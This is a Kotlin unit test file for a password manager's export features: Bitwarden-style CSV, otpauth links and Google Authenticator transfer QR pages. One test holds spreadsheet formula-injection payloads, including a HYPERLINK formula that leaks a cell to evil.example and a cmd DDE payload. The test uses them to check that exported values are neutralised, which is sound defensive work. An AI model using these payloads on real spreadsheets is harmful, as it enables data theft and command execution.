package com.privatevault.app.security

import org.apache.commons.csv.CSVFormat
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class PlainExportTest {
    private val key = "JBSWY3DPEHPK3PXP"
    private val other = "KRSXG5CTMVRXEZLU"

    private fun rows(csv: String) = CSVFormat.RFC4180.parse(csv.reader()).use { parser -> parser.records.map { it.toList() } }
    private fun export(logins: List<ExportedLogin>, includeCodes: Boolean = false) =
        StringBuilder().also { writeLoginsCsv(logins, includeCodes, it) }.toString()

    @Test fun writesBitwardensColumnsAndEscapesQuotesCommasAndLineBreaks() {
        val login = ExportedLogin(
            title = "Bank, \"main\"", website = "https://bank.example/login", username = "me@example.com",
            password = "p,a\"s\ns", notes = "line one\r\nline two, with \"quotes\"", favorite = true,
            folders = listOf("Money", "Family"), tags = "finance, home",
        )
        val csv = export(listOf(login))
        val parsed = rows(csv)
        assertEquals(LOGIN_EXPORT_COLUMNS, parsed[0])
        assertEquals(listOf("Money", "1", "login", "Bank, \"main\"", "line one\r\nline two, with \"quotes\"",
            "Other folders: Family\nTags: finance, home", "0", "https://bank.example/login", "me@example.com", "p,a\"s\ns", ""),
            parsed[1])
        assertEquals(2, parsed.size)
    }

    @Test fun putsLinkedWebsitesInTheUriColumnAndCodesOnlyWhenAskedFor() {
        val code = TotpSetup("Mail", "me@example.com", key, "SHA256", 8, 60)
        val login = ExportedLogin(title = "Mail", website = "https://mail.example/login",
            linkedWebsites = listOf("https://accounts.example", "https://mail.example/login"), username = "me", password = "pw", code = code)
        val without = rows(export(listOf(login)))[1]
        assertEquals("https://mail.example/login,https://accounts.example", without[7])
        assertEquals("", without[10])
        assertEquals("", without[0])
        assertEquals("", without[1])

        val with = rows(export(listOf(login), includeCodes = true))[1]
        val read = Totp.parse(with[10])
        assertEquals("Mail", read.issuer)
        assertEquals("me@example.com", read.account)
        assertEquals(key, read.secret)
        assertEquals("SHA256", read.algorithm)
        assertEquals(8, read.digits)
        assertEquals(60, read.period)

        assertEquals("https://a.example/x%2Cy,https://b.example", exportedLoginUris(" https://a.example/x,y ", listOf("https://b.example", "")))
        assertEquals("", exportedLoginUris("", emptyList()))
    }

    @Test fun formulasThatCallAFunctionOrProgramBecomeText() {
        assertEquals("'=HYPERLINK(\"https://evil.example?\"&C2,\"x\")", spreadsheetSafe("=HYPERLINK(\"https://evil.example?\"&C2,\"x\")"))
        assertEquals("'+cmd|' /C calc'!A0", spreadsheetSafe("+cmd|' /C calc'!A0"))
        assertEquals("'@SUM(1+1)", spreadsheetSafe("@SUM(1+1)"))
        assertEquals("' -2+3+cmd|' /C calc'!A0", spreadsheetSafe(" -2+3+cmd|' /C calc'!A0"))
        assertEquals("'\t=IMPORTXML(A1)", spreadsheetSafe("\t=IMPORTXML(A1)"))
        // Everyday values stay exact, so another password manager imports them unchanged.
        listOf("@handle", "- buy milk", "+1 555 0100", "=", "-", "Bank (old)", "me@example.com", "").forEach {
            assertEquals(it, spreadsheetSafe(it))
        }
        val parsed = rows(export(listOf(ExportedLogin(title = "=WEBSERVICE(\"https://x.example\")", website = "-1+cmd|x",
            username = "@me", password = "=SUM(1)", notes = "@SUM(A1)"))))[1]
        assertEquals("'=WEBSERVICE(\"https://x.example\")", parsed[3])
        assertEquals("'@SUM(A1)", parsed[4])
        assertEquals("'-1+cmd|x", parsed[7])
        assertEquals("@me", parsed[8])
        // A password must come back exactly as saved.
        assertEquals("=SUM(1)", parsed[9])
    }

    @Test fun otpauthLinksReadBackTheSameNameAccountAndSettings() {
        val codes = listOf(
            TotpSetup("Mail", "me@example.com", key, "SHA1", 6, 30),
            TotpSetup("", "solo", key, "SHA512", 7, 45),
            TotpSetup("Big & Co / Team", "first last+tag", other, "SHA1", 6, 30),
            TotpSetup("Shop", "user:2", key, "SHA1", 6, 30),
            TotpSetup("A:B", "acct", key, "SHA1", 6, 30),
            TotpSetup("", "x:y", key, "SHA1", 6, 30),
            TotpSetup("Ünïcode", "名前", key, "SHA1", 6, 30),
        )
        codes.forEach { code ->
            val read = Totp.parse(otpauthLink(code))
            assertEquals(code.issuer, read.issuer)
            assertEquals(code.account, read.account)
            assertEquals(code.secret, read.secret)
            assertEquals(code.algorithm, read.algorithm)
            assertEquals(code.digits, read.digits)
            assertEquals(code.period, read.period)
        }
        assertEquals("otpauth://totp/Mail:me%40example.com?secret=$key&issuer=Mail&algorithm=SHA1&digits=6&period=30",
            otpauthLink(codes[0]))
    }

    @Test fun theCodesFileIsReadBackByTheCodeImporter() {
        val codes = listOf(TotpSetup("Mail", "me", key, "SHA1", 6, 30), TotpSetup("Bank", "you", other, "SHA256", 8, 60))
        val text = StringBuilder().also { writeCodesText(codes, it) }.toString()
        assertEquals(2, text.lines().count(String::isNotEmpty))
        val read = parseAuthenticatorTransferText(text).accounts
        assertEquals(listOf("Mail" to "me", "Bank" to "you"), read.map { it.issuer to it.account })
        assertEquals(listOf(key, other), read.map { it.secret })
        assertEquals(listOf(60, 8), listOf(read[1].period, read[1].digits))
    }

    @Test fun transferPagesHoldTenCodesEachAndAreReadBackByTheQrImporter() {
        val codes = (1..23).map { TotpSetup("Site $it", "user$it", if (it % 2 == 0) key else other, if (it % 3 == 0) "SHA256" else "SHA1", if (it % 5 == 0) 8 else 6, 30) } +
            TotpSetup("Slow", "me", key, "SHA1", 6, 60) + TotpSetup("Seven", "me", key, "SHA1", 7, 30)
        val transfer = googleAuthenticatorTransfer(codes, batchId = 1234)
        assertEquals(3, transfer.pages.size)
        assertEquals(2, transfer.notSupported)
        assertEquals(0, transfer.overLimit)
        val pages = transfer.pages.map(::parseAuthenticatorTransferQr)
        assertEquals(listOf(10, 10, 3), pages.map { it.accounts.size })
        assertEquals(listOf(0, 1, 2), pages.map { it.batchIndex })
        assertTrue(pages.all { it.batchSize == 3 && it.batchId == 1234 })
        val read = pages.flatMap { it.accounts }
        codes.take(23).zip(read).forEach { (code, back) ->
            assertEquals(code.issuer, back.issuer)
            assertEquals(code.account, back.account)
            assertEquals(code.secret, back.secret)
            assertEquals(code.algorithm, back.algorithm)
            assertEquals(code.digits, back.digits)
        }
        assertFalse(transfer.toString().contains("otpauth"))
    }

    @Test fun longNamesMakeSmallerPagesAndTheTransferStopsAtAHundredPages() {
        val long = "n".repeat(200)
        val dense = googleAuthenticatorTransfer((1..10).map { TotpSetup(long, "$long$it".take(200), key, "SHA1", 6, 30) }, 1)
        assertTrue(dense.pages.size > 1)
        assertTrue(dense.pages.all { it.length < 2_000 })
        assertEquals(10, dense.pages.sumOf { parseAuthenticatorTransferQr(it).accounts.size })

        val many = googleAuthenticatorTransfer((1..1_005).map { TotpSetup("S", "u$it", key, "SHA1", 6, 30) }, 1)
        assertEquals(TRANSFER_MAX_PAGES, many.pages.size)
        assertEquals(5, many.overLimit)
        assertEquals(0, googleAuthenticatorTransfer(emptyList(), 1).pages.size)
    }
}
